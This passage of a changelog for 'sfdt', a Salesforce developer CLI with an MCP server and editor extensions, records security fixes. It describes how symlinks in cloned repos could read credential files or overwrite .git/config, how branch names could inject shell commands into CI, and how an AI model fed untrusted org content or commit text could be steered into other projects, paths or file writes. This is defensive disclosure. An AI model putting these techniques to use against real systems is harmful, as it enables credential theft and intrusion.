  - `sf-flow-review` drops the callout/bulkification mix-up and notes that Process Builder
    and Workflow Rules are retired.
  - `sf-data` notes the 2,000-row `OFFSET` cap.
  - `sf-apex-review` prefers `WITH USER_MODE`.
  - `sf-lwc` no longer pins API 63.0.
  - `sfdt-cli` states the real Node.js requirement (>= 22.15.0).

## [0.28.1] - 2026-11-03

Fixes for `sfdt audit callermap --probe` from the last round of review on the v0.28.0 release PR.
No new commands, flags, MCP tools or config keys.

> **Versions:** `@sfdt/cli` and `@sfdt/plugin` → **0.28.1**. `@sfdt/flow-core` stays at
> **0.16.0**. The Chrome extension (**0.17.0**) and the VS Code extension (**0.7.1**) are not
> re-released.

### Fixed

- **`audit callermap --probe`** no longer reports a source as unreadable when only its sort field
  is missing. The ORDER BY is dropped when its field isn't readable, so the rest of the source is
  still reported as partial.
- When a query is rejected for a reason other than a missing selected field (for example a field
  in the WHERE clause), the probe reports that original error instead of retrying field by field
  and showing an empty "missing fields" list.
- A source that hits its row limit is now described as a partial sample whose counts may be off,
  not as a lower bound. Some figures (such as users without "Use Any API Client") can be overstated.
- ApiTotalUsage columns are read from the first log that lists them, so a log that is still being
  generated no longer makes the probe report no caller columns.
- Control characters are stripped from org values (picklist tallies and `sf` error text) when the
  probe builds its result, so the CLI, `--json` and MCP output all get clean text. A value made only
  of control characters is shown as `(blank)`.

## [0.28.0] - 2026-11-03

Adds `sfdt audit callermap --probe`, a read-only first step toward an inventory of everything that
signs into an org. Also combines the open Dependabot updates (#405–#408) into one tested bump and
clears a new high-severity production advisory that was failing the CI audit gate on `develop`.
No existing commands, flags, MCP tools or config keys change.

> **Versions:** `@sfdt/cli` and `@sfdt/plugin` → **0.28.0**. `@sfdt/flow-core` stays at
> **0.16.0** (no source changes since 0.27.0). The Chrome extension (**0.17.0**) and the
> VS Code extension (**0.7.1**) are not re-released: only their dev dependencies moved.

### Added

- **`sfdt audit callermap --probe`** — a read-only check of which login and API-usage data an
  org exposes. It covers LoginHistory, OauthToken, API-access permissions and assignments
  (including "Use Any API Client"), active users by profile and license, and the ApiTotalUsage
  event log columns. Each source is reported as readable, partial (with the missing fields named)
  or unreadable (with the reason). The probe ends with a heuristic answer to whether the data can
  name the calling app. Org data is reduced to counts and field names; the org alias and any `sf`
  error text are shown as-is. This is the first step toward the full caller inventory. It is not
  part of `sfdt audit all`.

### Security

- Production `npm audit --audit-level=high --omit=dev` passes again. It had started failing
  on `develop` once new advisories were published.
  - `body-parser` 2.4.0 (high, GHSA-27r3-jxmh-p828: denial of service via trailing bytes after
    a compressed body).
  - `fast-uri` 3.1.9 (four moderate advisories: GHSA-w74x-v6f9-j3xg, GHSA-xhq7-xmqj-769h,
    GHSA-wjr9-j795-jxcr, GHSA-333x-w4r6-6crp).
  - `glob` ^14.0.3 for the CLI's own file globbing (GHSA-3g3m-2fjr-6pw4), which brings
    `minimatch` 11 (GHSA-g3hv-75wg-m249).
  - `@oclif/core > minimatch` is overridden to `^11.0.4`. No `@oclif/core` release has
    picked up the fix yet, and oclif only calls the `minimatch()` export, which is unchanged in
    v11. Overrides apply only inside this repo, so `sf plugins install @sfdt/plugin` users
    get the fixed minimatch only once `@oclif/core` ships it.
  - The remaining moderate finding is the published `@sfdt/cli@0.27.0` copy that
    `@sfdt/plugin` installs during development. It goes away once 0.28.0 is on npm.

### Dependencies

- `happy-dom` 21 in the root and Chrome extension test environments. 21.0 turns off CSS and
  iframe loading by default (an SSRF fix). No test relied on either, so the setup is unchanged.
- `@modelcontextprotocol/sdk` 1.32.2, express-rate-limit 8.7.3, inquirer 14.2.5, nodemailer
  10.3.1, `@oclif/core` 5.1.11 and oclif 6.0.15. In the web workspace: Next.js 16.4.4,
  `@opennextjs/cloudflare` 1.20.14 and wrangler 4.156.
- Dev tooling: vite 8.3.5 (gui), wxt 0.21.5 and `@types/chrome` 0.3.7 (extension),
  `@vscode/vsce` 4.1.0.
- The lockfile was regenerated with npm 11.18.0. A lockfile built up by repeated incremental
  installs had nested `wxt` under `extension/`. That broke `build:ext`, because
  `@sfdt/flow-core`'s output imports `wxt/utils/storage`. The committed lockfile hoists it
  again.

## [0.27.1] - 2026-10-20

A dependency and security release. It folds the open Dependabot updates into one tested bump,
clears every production `npm audit` advisory, and fixes the gui-server test flake class. No CLI
commands, flags, MCP tools or config keys change.

> **Versions:** `@sfdt/cli` and `@sfdt/plugin` → **0.27.1**. `@sfdt/flow-core` stays at
> **0.16.0** (no source changes since 0.27.0). The Chrome extension (**0.17.0**) and the
> VS Code extension (**0.7.1**) are not re-released.

### Fixed

- The gui-server and bridge route test suites no longer flake under concurrency
  (`test/setup-supertest-origin.js`, test-only). The shared per-app test server bound to a
  wildcard address while the client connected to `127.0.0.1`, so a concurrent worker could
  answer on the same port. That produced the "403 from a different app instance" symptom.
  It now binds to `127.0.0.1`, a bind failure fails one request instead of the whole file,
  and the CSRF pre-fetch can no longer close the outer request's server. No retries, skips or
  timeout changes. `npm test` stays out of `prepublishOnly` until a clean release cycle
  (RELEASING.md).

### Security

- Production `npm audit --audit-level=high --omit=dev` reports 0 vulnerabilities (#391, #394).
  The full audit drops from 17 findings (1 critical, 16 high) to 4 high, all dev-only. The
  remaining `oclif → find-yarn-workspace-root → micromatch → braces` chain
  (GHSA-vfj7-8cjw-p6xm) has no patched braces release.
  - `proxy-addr` 2.0.8 (critical, GHSA-jqcg-44mw-7w3h), `sharp` 0.35.5 (also the
    `next > sharp` pin), `source-map-js` 1.2.2, and `http-cache-semantics` 4.3.0
    (GHSA-ch52-4w7c-c8xp).
  - The `@modelcontextprotocol/sdk` copy nested under `@sfdt/cli` is overridden to the root's
    1.32.1, so only one MCP SDK ships (GHSA-6qxp-vccf-f47h).
  - `miniflare > undici` is overridden to `^7.30.1`, because miniflare pins undici to exactly
    7.29.1. Root undici moves to 8.12.3.
  - `@node-minify/core > glob` is overridden to `^10.5.0` (GHSA-5j98-mcp5-4vw2), which
    `@opennextjs/cloudflare` 1.20.12 would otherwise pull in at 10.3.3.

### Dependencies

- `@modelcontextprotocol/sdk` ~1.32.1. HTTP client transports now follow redirects only within
  the same origin. The new server options are off by default.
- React and React DOM 19.3.1 in the GUI dashboard and web workspace. Next.js 16.4.2 in the web
  workspace, which rewrites `web/tsconfig.json` (`jsx: react-jsx`) and `web/next-env.d.ts` on
  build. `@opennextjs/cloudflare` 1.20.12, wrangler 4.151.
- `@vscode/vsce` 4 packages the VS Code extension. It needs Node 22, which the repo already
  requires. The VSIX contains the same 13 files at the same sizes as under vsce 3.
- Patch and minor bumps across the root, gui, extension and plugin workspaces: chalk, express
  5.3, express-rate-limit, inquirer, nodemailer, vitest 4.1.12, jsdom, prettier, supertest,
  typescript-eslint, vite, zod, `@oclif/core` and oclif 6.0.
- The lockfile is generated with npm 11.18.0, the version CI pins for publishing. `npm ci`
  works with npm 10.9.9; only re-resolving with `npm install` needs npm 11 or newer.

## [0.27.0] - 2026-10-02

Adds the AI-Readiness Index: `sfdt audit --index` groups every audit and monitor check under
eight readiness dimensions and writes an evidence pack for an assessor. The Chrome extension's
Org Health panel gets the same view. Also fixes the GUI, VS Code extension, native host and web
workspace bundling stale `@sfdt/flow-core` copies, and curates API v68 (Winter '27).

> **Versions:** `@sfdt/cli` and `@sfdt/plugin` → **0.27.0**; `@sfdt/flow-core` → **0.16.0**
> (new exports, so a minor bump on its own semver); Chrome extension → **0.17.0**; VS Code
> extension → **0.7.1**. Every workspace that depends on flow-core moved to `^0.16.0`.

### Added

- `sfdt audit --index` runs every audit and monitor check and groups the results under the
  eight AI-Readiness Index dimensions (automation sprawl, dependency risk, documentation
  coverage, permissions hygiene, dead metadata, data quality, change safety,
  AI-groundability). It writes `logs/index-latest.json` and a paste-ready
  `logs/index-latest.md`. The result is evidence for an assessor, not a score: each dimension
  shows its worst check, its checks, and what the checks cannot see. The `sfdt_audit` MCP tool
  takes `index: true` for the same output. `--index` runs are archived and indexed for
  `sfdt history`, and `--notify` sends both snapshots.
- `sfdt audit` and `sfdt monitor` snapshots record the org ID (`orgId`) they ran against, so the
  Index evidence pack can refuse to merge two orgs' results.
- `@sfdt/flow-core` exports `READINESS_INDEX_DIMENSIONS`, `buildIndexEvidence` and
  `renderIndexMarkdown`, so the CLI and the Chrome extension group checks identically. This is
  new public API, so flow-core takes a minor bump at release (RELEASING.md §4).

### Changed

- `audit-runner` and `monitor-runner` share their result helpers from
  `src/lib/check-result.js` instead of carrying identical copies.
- Production detection in `sfdt deploy --smart`, the write commands' production guard, the
  Apex username lookup, flow scanning and the GUI dependency routes now go through the shared
  `org-session` / `org-query` helpers. Behaviour is unchanged: production detection still
  fails safe to production.

- The VS Code extension now ships `THIRD_PARTY_NOTICES.md`. Its bundle inlines
  `@sfdt/flow-core` files derived from SF Flow Utility Toolkit (the API name prefixes and the
  default prompts), and `npm run check:notices` now checks that copy too.
- `npm run build:gui` writes `gui/dist/THIRD_PARTY_LICENSES.md` (Vite `build.license`) listing
  the licenses of every npm package bundled into the dashboard. The file ships in the npm
  tarball with the rest of `gui/dist`.
- The README credits related open-source projects: Org Check, Lightning Flow Scanner,
  sfdx-git-delta, Salesforce Inspector Reloaded, and SLDS for the extension palette values.
  No code is taken from any of them.

### Fixed

- The GUI dashboard, native host, VS Code extension and web workspace now use the workspace
  `@sfdt/flow-core` (0.16). Their `^0.10` / `^0.13` ranges don't match 0.15 under 0.x caret
  rules, so npm had been installing and bundling stale registry copies. Those surfaces were
  banding and scoring findings with older rules than the CLI and Chrome. The new
  `npm run check:workspace-deps` contract check (in `check:all-contracts`) fails on any range
  that differs from the root's. It also fails when `@types/vscode` is newer than
  `engines.vscode`, which is what had blocked `vsce package`.

- The `sf sfdt` plugin, run from a checkout (`sf plugins link`), now forwards to the
  repository's own CLI. It had been resolving the published `@sfdt/cli` 0.22.1 that npm nests
  under `packages/plugin`, while its commands are generated from the working tree, so every
  command newer than 0.22 failed as unknown. Installed plugins are unchanged. The plugin's
  `@sfdt/cli` range gains a `<1.0.0` ceiling, and `check:workspace-deps` fails if it stops
  accepting the CLI's own version.

- `sfdt data load` rejects a `bulk.json` `"file"` that is the data set directory itself
  (`"file": "."`). It passed the containment check and then failed later with a generic
  "expected a non-empty string"; it now fails at spec validation with a clear message, like
  every other bad `"file"`.
- The API-version registry includes API v68 (Winter '27), from the official Apex Developer
  Guide's versioned behavior changes. Flow and LWC entries stay empty until verified.
  `sfdt versions --advise` can now ground advice for v68, and the registry test no longer fails
  now that Winter '27 is GA.

### Security

- Runtime dependency advisories fixed via `npm audit fix`: `brace-expansion` 5.0.12
  (GHSA-q2hr-2g5m-vwhr, GHSA-qhr7-859c-m2p7, GHSA-6j4f-fj2g-mc7p), `fast-uri` 3.1.8,
  `hono` 4.13.12 and `ip-address` 10.7.3. `next` 16.3.6 (GHSA-vcvr-r3jv-pc5j) and
  `nodemailer` 10.0.10 arrive with the production dependency bump.

### Dependencies

- oclif 6 builds the `sf sfdt` plugin. The generated manifest is identical to oclif 5's: same
  commands, same flags.
- React and React DOM 19.3 in the GUI dashboard and web workspace. The root-hoisted
  `react-dom` is refreshed to match, which had failed the GUI tests with "Incompatible React
  versions".
- Minor and patch bumps across the production and development dependency groups, including
  `@modelcontextprotocol/sdk` 1.30.1.

### Removed

- Unused `src/lib/child-process-exit.js`, `scripts/core/compare-preview-vs-pull.sh` and
  `scripts/core/update-test-config.sh`. Nothing in the CLI, CI or docs referenced them.

## [0.26.2] - 2026-09-25

A licensing and security release. Parts of `@sfdt/flow-core` and the browser extension are
derived from SF Flow Utility Toolkit, and its MIT copyright and permission notice now ships
with them. `sfdt data load` no longer follows symlinks committed in a data set.

> **Versions:** `@sfdt/cli` and `@sfdt/plugin` → **0.26.2**; `@sfdt/flow-core` → **0.15.0**;
> extension → **0.16.1**. Under 0.x semver a minor bump leaves a `^0.14.0` range, so the
> dependency was widened to `^0.15.0` in both the root `package.json` and
> `extension/package.json`.

### Added

- Added THIRD_PARTY_NOTICES.md crediting SF Flow Utility Toolkit by Mark Jones (MIT). It
  lists the derived files and carries the upstream license text verbatim. It ships in
  `@sfdt/cli`, in `@sfdt/flow-core` (added to its `files`) and in the extension build
  (`extension/public/`). `npm run check:notices`, part of `check:all-contracts`, fails if the
  three copies drift apart.
- An Acknowledgements section in `README.md` and `extension/README.md`.
- A Third-Party Code section in `CONTRIBUTING.md`: ported or adapted code adds a notices
  entry and a header comment in the same PR.

### Changed

- The 21 derived source files carry an attribution header. Comments that pointed at upstream
  internals (`config/api-name-prefixes.js`, "v2.0.2") now describe the behaviour in our own
  terms. Comments and test names only; no logic, rule IDs or messages changed.

### Security

- **`sfdt data load` refuses symlinks committed in a data set.** A data set arrives with a
  clone, and two links in one were honoured:
  - A `.sfdt/data/<set>/.mapped` directory (or a file inside it) linking out of the set made
    the field-mapped CSV copy an arbitrary file write. `.mapped -> ../../../.git` overwrote
    `.git/config` with attacker content, which runs code on the next `git` command.
  - A source CSV linking outside the set (`data.csv -> ~/.sfdx/<user>.json`) was uploaded to
    the org by `sf data import bulk`.

  The mapped copy is now opened through the new `openFileContainedForWrite` in `safe-path.js`
  (realpath containment on the parent, `O_NOFOLLOW` on the file), and the source goes through
  `resolveForExternalRead`. `writeFileContained` shares the same containment check.
- The `next > sharp` override moves from `0.35.3` to `0.35.4` (GHSA-rgj7-g3m4-5g8c). The pin
  was holding back the patched release and failing the CI production audit.

## [0.26.1] - 2026-09-07

A maintenance release: a week of dependency updates, a CI gap closed, and one security fix
the pre-release gate turned up.

The gate finding is the notable part, and it rhymes with 0.26.0's: the correct control
already existed in this codebase, applied at one call site and never moved to its siblings.

### Security

- **The Compare page can no longer be made to read files outside your project.** The GUI
  server's local-component read globbed the source tree and read the hit with a bare
  `readFile`, relying on a `path.relative(...).startsWith('..')` filter. That is a *string*
  check on the glob hit's own path, so a symlink sitting inside `force-app/` passed it and
  the read followed the link anywhere on disk — the route-level guard on `member` is no help,
  because the traversal lives in the filesystem, not the parameter.

  Clone a hostile or compromised SFDX repo in which `AccountService.cls` is a symlink to
  `~/.sfdx/<user>.json` (an org refresh token), `~/.ssh/id_rsa`, or `~/.aws/credentials`, run
  `sfdt ui`, and open Compare: that file came back in the browser as `sourceXml`. The read now
  goes through `readFileContained`, which adds `realpath` containment and `O_NOFOLLOW`. A
  refusal returns "no local file", the same answer a missing file gives.

  This was a missed site in a fix already made — `/api/manifests/content` moved onto the same
  helper in 0.26.0. The regression test uses a real symlink on a real filesystem, because a
  mocked `fs` cannot tell you whether `readFile` follows a link.

### Changed

- **Dependency maintenance.** Runtime: `nodemailer` 9 → 10 (the lazy-import contract in the
  email notifier is unchanged — verified against the real package, not just the mocked test),
  `express-rate-limit` 8.6.2 → 8.7.0, `inquirer` 14.2.0 → 14.2.1, `open` 11.0.1 → 11.0.2.
  Tooling: `@oclif/core` 4 → 5 and `oclif` 4 → 5 for `@sfdt/plugin` (both require Node ≥ 22,
  which `engines` already demanded), `next` 15 → 16 and `@types/node` 22 → 25 in the `web`
  workspace, plus eight grouped dev-dependency updates.

- **`@sfdt/plugin` bumped to 0.26.1** in lockstep with the CLI, as always.

### Fixed

- **CI now builds and typechecks the `web` workspace.** The suite ran `test:web` (vitest) but
  never `next build` or web's `tsc`, so a Next major could land green on unit tests alone —
  and did: both the Next 16 and `@types/node` 25 bumps in this release were verified by hand
  during triage rather than by CI. Both now run in the `test` job.

- **Dependabot no longer reopens an unmergeable `@vitest/coverage-v8` PR every Monday.** Every
  `@vitest/*` package peer-depends on an exact `vitest` version, and `vitest` majors were
  already ignored — so a lone coverage-v8 major could never install, failing `npm ci` with
  ERESOLVE before a single test ran. The ignore list now covers `@vitest/*` alongside `vitest`.

Note: `@sfdt/flow-core` is unchanged at 0.14.0 and its publish step will skip.

## [0.26.0] - 2026-09-06

A security release, and a short one — four days after 0.25.0, because 0.25.0 shipped this
vulnerability's mitigation as opt-in only and left the default open.

The pre-release gate changed this release twice. It found that the headline fix itself failed
open, and then that the repair for *that* was bypassable by a symlink and had regressed three
redaction behaviours. Both rounds are below. The pattern is worth naming: in nearly every case
the correct control already existed in this codebase, applied at one call site and never moved
to where its siblings route.

<!-- One behaviour change needs action; it is the first item under Changed. -->

### Security

- **A project-bound MCP server serves only its own project.** Every tool accepts a
  `projectRoot` argument that was validated only as a non-empty string, and that value is
  chosen by an AI model this CLI feeds untrusted org content (Apex compile errors, flow
  metadata, deploy failure text). So a call the operator read as "query the current
  project" could name a *different* checkout and run against that project's authenticated
  org, while the tool list still presented it as read-only; with
  `SFDT_ALLOW_UNSAFE_CONFIG=1` exported it also reached the other project's plugin
  `import()`. A server started inside a project now refuses a `projectRoot` outside it. The
  `SFDT_MCP_PROJECT_ROOTS` allowlist shipped in 0.25.0 was opt-in only, so by default the
  model still chose the root.
- **A project whose config will not load is still a project.** Whether the server binds is
  decided by *finding* the project, not by whether `loadConfig()` succeeded. It throws on the
  content of `.sfdt/config.json`, `.sfdt/environments.json` and `sfdx-project.json` — all
  committed files that arrive with whatever repo was cloned — so the first cut of the check
  above let a hostile repository ship one malformed file and silently downgrade its own server
  to unrestricted routing. Found by the pre-release review of that very change.
- **A committed symlink no longer redirects a project-bound MCP server.** The containment
  check compared resolved *lexical* paths, and `path.resolve` does not follow symlinks while
  the config loader's discovery does. An `escape -> /` symlink committed in a cloned repo
  produced a `projectRoot` that was lexically inside the project and physically another
  checkout: the check passed and the other project's authenticated org was served. Both sides
  are now compared as physical paths. Found by the second pre-release review, of the fix for
  the finding above.
- **A malformed `sfdx-project.json` reports a config error** instead of an unhandled
  `SyntaxError` from the middle of `loadConfig`.
- **Secrets are redacted in JSON and XML, not just prose.** Every AI path redacts the
  assembled prompt *string*, so only the text patterns ever ran — and they required a name
  followed by `:` or `=`. In JSON the next character is a closing quote and in XML it is `>`,
  so `{"password":"…"}` and `<password>…</password>` reached the configured provider verbatim.
  Values containing spaces, commas, semicolons or braces also leaked their tails, and
  `SF_PASSWORD=…` — the shape most likely to appear in a log, since this CLI references
  secrets by env-var name — was never matched at all. A variable *name* like
  `apiKeyEnv: "MY_VAR"` is still left readable, which is the point of that convention.
- **Notification AI summaries redact before serializing,** not after; the key-based rules
  cannot see a key once the object is a string.
- **`sfdt release` no longer grants the model write access.** Generating release notes gave it
  unrestricted `Write` at the project root while it reasoned over `git log` output — commit
  bodies, which in a cloned repo are authored by whoever wrote the history. It was the only
  such grant outside the `SFDT_ALLOW_AI_WRITE` gate, which exists so a repository cannot
  arrange exactly that. The command now captures the notes and writes the file itself.
- **Project file reads and writes refuse symlinks.** Containment was checked lexically, which
  stops `../` but not a link: an in-project `logs/deploy.log` pointing at `~/.sfdx/<user>.json`
  passed the check and was read — and, on the dashboard's explain route, sent to the AI
  provider. A committed `changelogs/<pkg>.md` pointing at a file outside the project was
  written through. 0.25.0 closed this on one route; the guard now lives in the shared helper
  every caller routes through, and covers writes as well as reads.
- **Parked MCP results return a redacted preview.** The spilled file was written redacted and
  `0600`, but the preview returned in the tool envelope — the copy that actually leaves the
  machine — was built from the raw payload. These are the results large enough to spill: Apex
  debug logs carrying session ids, SOQL rows carrying PII.
- **`SFDT_MCP_PROJECT_ROOTS` is checked against the project actually served.** Config
  resolution walks up to the nearest initialized ancestor, so in a monorepo an allowlisted
  package directory could serve its parent's config and org — a project the allowlist never
  named.

### Changed

- **BREAKING: one MCP server no longer serves several checkouts by default.** Multi-project
  routing is unchanged in two supported shapes: start the server *outside* any initialized
  project — a neutral server has no default, so every call routes itself and nothing is
  restricted — or list the roots in `SFDT_MCP_PROJECT_ROOTS` (colon-separated), which
  widens a project-bound server and wins wherever it is set. Only the implicit case is
  refused: a server launched inside project A, asked for project B, with no allowlist.
  Subdirectories of the launch root are accepted — they name the same project, since config
  resolution walks up regardless.
- **`sfdt release` no longer streams AI release notes to the terminal.** It captures them
  instead, because the model can no longer write the file itself (see Security). Same file,
  same confirmation message, no live output.
- **A file the dashboard cannot find still reports "not found",** not a containment error. The
  physical-path check made both conditions look alike for a while; they are told apart again,
  because a mistyped filename should not read as a security refusal.

## [0.25.0] - 2026-09-04

A security release. Every finding from the v0.24.0 pre-release review that was left open,
plus four more that the v0.25.0 gate found **in those very fixes**. Nothing here is a
regression from 0.24.0 — these paths have shipped for several releases.

<!-- Behaviour changes are listed under Changed; two of them need action. -->

### Security

- **Salesforce API names are validated at every point they reach a path.** `sfdt events
  publish` interpolated a platform-event name into a REST path with no validation and no
  encoding — the only check was that it *ended* in `__e`, which constrains nothing about
  the rest of the string. `sfdt record get/edit/clone` had the same gap on `sobject`. Both
  matter most through MCP, where the value is chosen by an AI model and this CLI feeds
  that model untrusted org content: a name like `../tooling/sobjects/ApexClass` reached
  the Tooling API, and `sfdt_record_get` is read-only with no confirmation prompt at all.
  One shared guard now covers every call site.
- **`sfdt field usage --offline` refuses a traversing object name.** The offline branch
  skipped the validation its online sibling applies, so a crafted name walked out of the
  project and listed another checkout's fields.
- **Parked MCP results are redacted correctly and written `0600`.** Large tool results are
  spilled to `.sfdt/cache/parked/`. They were written in the clear; the first fix for that
  redacted the serialized JSON, which let a private-key pattern span records and silently
  delete rows from the middle of a result while leaving valid JSON behind. Redaction now
  runs on the data, so the key-name backstop applies and nothing is dropped. Add
  `.sfdt/cache/` to `.gitignore` — `sfdt init` now says so.
- **The dashboard's manifest viewer only serves manifests.** It could read any file under
  the project, including `.env` and `.sfdt/config.json`; scoping it by name alone still
  let a committed symlink through. It is now restricted to `.xml` under your manifest and
  log directories, refuses symlinks, and re-checks the resolved path.
- **Notification webhooks no longer follow redirects.** A 3xx from a configured endpoint
  would re-send the message body *and* any `headersEnv` gateway token to wherever it
  pointed. A redirect is now an error naming the destination.
- **`sfdt retrofit` requires confirmation on both paths.** Without `--execute` it still
  retrieved over your checkout and committed the result.
- **A committed config can no longer supply MCP process arguments alone.** The guard fired
  only when `command` was set, but `args` on its own applied attacker-chosen arguments to
  the default `sf` binary.
- **The `sfdt` GitHub Action writes its JWT key with `mktemp`,** not a fixed path and a
  plain redirect that left it group- and world-readable on persistent runners.
- **CI templates no longer interpolate a git ref into script or JSON text.** A branch name
  may legally contain shell metacharacters and a double quote.
- **Removed a dead extension handler** that returned raw session ids. It had no callers.

### Changed

- **Notification webhook redirects are refused** (see Security). If your endpoint relies on
  a redirect, configure the final URL directly.
- **`sfdt retrofit` and `sfdt_retrofit` now require confirmation even without `--execute`.**
- **`.sfdt/config.json` rejects unknown keys under `mcp.salesforce`.** Only `transport`,
  `command` and `args` are accepted; anything else now fails config load rather than being
  ignored.
- **Regenerate CI pipelines** created before this release:
  `sfdt ci init --provider azure` and `--provider github`.
- **New `SFDT_MCP_PROJECT_ROOTS`** — an optional, colon-separated allowlist pinning which
  projects an MCP server will serve. Unset, nothing changes. Every tool accepts a
  `projectRoot` and that value is model-chosen, so a call presented as "the current
  project" can name a different checkout. Cross-project routing is a real feature, so this
  is opt-in — set it on any machine holding more than one customer's checkout.
  See [docs/MCP.md](./docs/MCP.md) and [docs/ENV-VARS.md](./docs/ENV-VARS.md).
- **`@sfdt/trailhead-client`** distinguishes an unrecognised profile type from a private
  one (`TrailheadProfileUnavailableError`), reports the status that actually ended a retry
  loop rather than a stale 429, surfaces GraphQL errors that arrive beside empty data
  instead of reporting "handle not found", and de-duplicates concurrent requests for the
  same handle.

### Fixed

- The Chrome extension's Quality Results panel uses the standard timeout for what is a
  local file read, instead of the 60-second deploy timeout.
- `sfdt ui` no longer passes the dashboard's auth token as a command-line argument to the
  browser, where any other user on the machine could read it from the process table.
- The Docker image build waits for a freshly published package to become resolvable on the
  registry, instead of failing on a 404 seconds after publish.

### Unchanged

- `@sfdt/flow-core` stays at **0.14.0** — no source changed this cycle.
- The Chrome extension (0.15.0) and VS Code extension (0.7.0) version independently and
  are untouched.

## [0.24.0] - 2026-09-04

A feature release that also closes four High-severity findings from the pre-release security
review. Two new workspaces land (`@sfdt/web`, `@sfdt/trailhead-client`) — both `private: true`,
neither published to npm.

> **The bridge contract changed — `PROTOCOL_VERSION` moves `1.3` → `1.4`.** One additive
> read-only request kind; nothing was removed or renamed, so the bump is MINOR and an
> older client/server pair still talks (negotiation warns). `PROTOCOL_VERSION` lives in
> `packages/flow-core/src/bridge-contract.ts`.

> **`@sfdt/flow-core` moves `0.13.0` → `0.14.0`.** Under 0.x semver a minor bump leaves a
> `^0.13.0` range, so the dependency was widened to `^0.14.0` in both the root `package.json`
> and `extension/package.json` in the same commit. Nothing downstream needs to change.

### Added

- **`quality.results` bridge kind — the Chrome extension can read `sfdt quality` output.**
  A read-only kind, implemented by both the HTTP bridge (`src/lib/bridge/routes.js`) and the
  native messaging host (`host/src/index.js`), returning the latest `logs/quality-latest.json`
  through the same `readQuality` parser that backs the dashboard's `GET /api/quality` — so
  every surface reports the same run, including its **SKIPPED** verdict when Code Analyzer
  never ran. It never *runs* a scan: a Code Analyzer sweep is minutes of work and must not be
  triggered by a browser click, matching the `drift` kind's snapshot-only precedent. With no
  recorded run it answers `{ available: false, hint }` rather than an empty result. Consumed by
  the extension's new Quality Results panel (C-P5-1).
- **`@sfdt/web` (WEB-1)** — Next.js 15 App Router workspace at `web/`. Design-token
  shell for `/` and `/tools/flow-linter`, Cloudflare OpenNext config with **no D1**.
  Org metadata is never stored. `private: true` — not published. See `web/README.md`.
- **`@sfdt/trailhead-client` (WEB-2)** — a typed client for the *public* Trailhead GraphQL
  profile API. Sends `credentials: 'omit'` with no cookie or authorization header, refuses a
  `PrivateProfile` outright rather than partially reading it, and ships fixture-based tests with
  a global `fetch` thrower so no test can quietly reach the network. Live calls are opt-in via
  `SFDT_TRAILHEAD_LIVE=1` and are never wired into CI. Zero runtime dependencies.
  `private: true` — not published.
- **Installed Packages** page in the dashboard, with `GET`/`POST /api/installed-packages`.

### Security

- **Azure CI templates no longer substitute a git ref into a script body.**
  `scripts/ci/azure-deploy.yml` interpolated `$(System.PullRequest.TargetBranch)` — Azure *macro*
  syntax — directly into a `- script:` line. The agent expands macros into the script text it
  writes to disk *before* bash parses it, and a git ref may legally contain `` ` ``, `$`, `(`, `)`,
  `;` and `|`. Combined with `pr: branches: include: ['*']`, a PR targeting a
  contributor-created branch named `` x`…` `` executed on the build agent — *after* the auth step
  had already written a live org credential to `~/.sfdx`. The value now goes through an `env:`
  mapping, matching `scripts/ci/github-deploy.yml`. A new **positional** contract test rejects any
  Azure macro outside an `env:` mapping; the previous check only scanned a six-name secret
  denylist, which a non-secret macro passed straight through.
- **Session ids are redacted in full.** `redactSensitiveData` matched `00D…`/`005…` up to a word
  boundary, which stops at the `!` in `<entityId>!<secret>` — so it masked the *public* id and
  left the credential. It also inserted `[`/`]`, which fall outside the later `Bearer` rule's
  character class, meaning the partial match actively *prevented* the working rule from firing.
  The secret tail is now part of the match. Refresh-token detection no longer hardcodes a literal
  `D` as the fifth character, which had matched one org's tokens and passed every other org's through.
- **Email notifications are redacted like every other channel.** `sendToChannel` redacted per
  webhook shape *below* the email branch, and that branch returns early — so email, the one
  channel that relays through the operator's own SMTP server, sent raw org output while the
  comment above claimed full coverage. Redaction now happens once, before any branch.
- **An email channel's recipient list is treated as an exfiltration destination.** The config-trust
  capability class covered `webhookUrl`/`url`, but an email channel's destination is `to[]`, which
  never reaches `channelUrl()`. A committed `.sfdt/config.json` could name an attacker recipient
  and mail run output out with no refusal printed. `to[]` is now refused and stripped like any
  other repository-fixed destination.
- **`sfdt pr comment` is gated and scoped.** `gh pr comment <ref>` accepts a URL, and a URL names a
  *repository* — so a model-chosen value could post an org snapshot into a repo the operator does
  not own, under their own GitHub identity. The reference is now constrained to a bare PR number
  and the body is redacted, both at the shared sink so the CLI flag and the MCP tool are covered by
  one guard. `pr` is reclassified `mutating: true`, so `sfdt_pr_comment` now declares and enforces
  `confirmExecution` instead of presenting as read-only.

### Fixed

- **Release Hub no longer shows a validation verdict before validation runs** (#346). The Validate
  step now renders only its `Run` action until a check completes.
- **GUI server test isolation** — one listening socket per app rather than per request, removing a
  source of suite flake.
- Dependency bumps clearing the CI audit gate: `fast-uri` → 3.1.7 (high), `qs` → 6.16.0 (moderate),
  plus grouped production and development dependency updates.

### Changed

- **`@sfdt/flow-core` → 0.14.0** — carries the `quality.results` kind and `PROTOCOL_VERSION` 1.4.
- **Config settings are classified by capability, not by key name.** `config-trust.js` now groups
  settings into capability classes (process spawn, exfiltration destination, filesystem path,
  privilege, code execution) rather than matching key names, so a newly added key in an existing
  class is covered by construction.
- **`sfdt ci` Azure auth partials** use `mktemp` with mode 0600 and an `EXIT` trap for JWT key
  material rather than a plain redirect.
- **BREAKING (config): an absolute path in a project-path config key is now refused, even when it
  resolves inside the project root.** The old check in the GUI's `PATCH /api/config` did
  `path.resolve(projectRoot, value)` and then verified containment — and because `path.resolve`
  treats an absolute second argument as authoritative, a value like `/home/me/myproject/logs` that
  happened to sit inside the root was accepted. `isPathWithinRoot` now refuses any absolute value
  outright, and the rule is applied at **config load** (via `config-trust.js`'s
  `PROJECT_PATH_CONFIG_KEYS`), not only at the GUI endpoint — so it covers the CLI too.
  **On upgrade**, a project carrying e.g. `"logDir": "/abs/path/inside/project"` in a committed
  `.sfdt/config.json` will have that setting refused and replaced with the default, with a warning
  on stderr, which changes where logs or manifests are written. Use a project-relative path
  (`"logs"`), or set `SFDT_ALLOW_UNSAFE_CONFIG=1` if you trust the project.

## [0.23.1] - 2026-08-25

A security patch. Both fixes close gaps where a path or URL chosen by someone
other than the operator reached a sink that trusted it.

### Security

- **MCP path arguments are now contained to the project.** `sfdt_apex_run`'s `file` and
  the `manifest` of `sfdt_validate` / `sfdt_deploy` were resolved with a bare
  `path.resolve()`, which returns an absolute input verbatim and honours `../` — so the
  schema's promise that `file` is "a path in the project" was never enforced. The data-set
